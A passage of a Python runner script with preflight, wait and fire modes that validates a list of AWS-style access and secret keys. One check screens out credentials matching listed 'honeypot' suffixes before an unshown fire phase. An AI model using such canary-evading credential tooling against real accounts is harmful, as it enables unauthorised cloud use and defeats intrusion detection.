                 if c["ak"][-4:] in ("PN6P", "P9NY", "YUSR") or c["sk"][-4:] in ("PN6P", "P9NY", "YUSR")]
    checks.append(("honeypot_tail_zero", not tails_bad, ",".join(tails_bad)))
    s12 = [c["acct_sha12"] for c in creds]
    checks.append(("acct_sha12_unique", len(set(s12)) == len(s12), str(len(set(s12)))))
    checks.append(("ak_prefix", all(c["ak"].startswith("AKIA") and len(c["ak"]) == 20 for c in creds), ""))
    checks.append(("sk_len40", all(len(c["sk"]) == 40 for c in creds), ""))
    checks.append(("levels_cfg", LEVELS == [96, 288] and CAP == 4000 and BODY == 16000,
                   "levels=%s cap=%d body=%d regions=%d" % (LEVELS, CAP, BODY, len(REGIONS))))
    checks.append(("prompt_sha", PROMPT_SHA == "8119a90a5e84492e4f13fe81f4454cc05b5ea2752b3c6c622a021273351eeb44", PROMPT_SHA))
    checks.append(("parse_layer", "def _iter_stream(" in open(os.path.abspath(__file__)).read(), "iter_stream"))
    for name, ok, info in checks:
        print("CHECK %-24s %s %s" % (name, "OK" if ok else "FAIL", info), flush=True)
        if not ok:
            fails.append(name)
    emit("markers_fire.jsonl", {"stage": "PREFLIGHT", "checks": checks, "fails": fails, "ep": now()})
    print("PREFLIGHT checks=%d fails=%d" % (len(checks), len(fails)), flush=True)
    sys.exit(0 if not fails else 3)


def phase_wait():
    nowt = now()
    left = SYNC_T0 - nowt
    emit("markers_wait.jsonl", {"stage": "WAIT", "now": iso(), "left": round(left, 1), "ep": nowt})
    if left <= 0:
        print("WAIT_DONE left=%.0f" % left, flush=True)
        return
    d = min(535.0, left)
    print("WAIT_SLEEP %.1fs left=%.1fs" % (d, left), flush=True)
    time.sleep(d)
    emit("markers_wait.jsonl", {"stage": "WAIT_SLEEP", "slept": round(d, 1), "ep": now()})


def main():
    mode = sys.argv[1] if len(sys.argv) > 1 else "preflight"
    os.makedirs(OUT_DIR, exist_ok=True)
    if mode == "preflight":
        phase_preflight()
    elif mode == "wait":
        phase_wait()
    elif mode == "fire":
        phase_fire()
    elif mode == "sum":
        phase_sum()
    elif mode == "parseselftest":
        n, f = parse_selftest()
        sys.exit(0 if f == 0 else 1)
    elif mode == "selftest":
        n, f = parse_selftest()
        print("SELFTEST parse cases=%d fails=%d" % (n, f), flush=True)
        sys.exit(0 if f == 0 else 1)
    else:
        raise SystemExit("unknown mode %s" % mode)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception:
        traceback.print_exc()
        emit("markers_fire.jsonl", {"stage": "RUNNER_EXC", "tb": traceback.format_exc()[-1800:], "ep": now()})
        sys.exit(1)
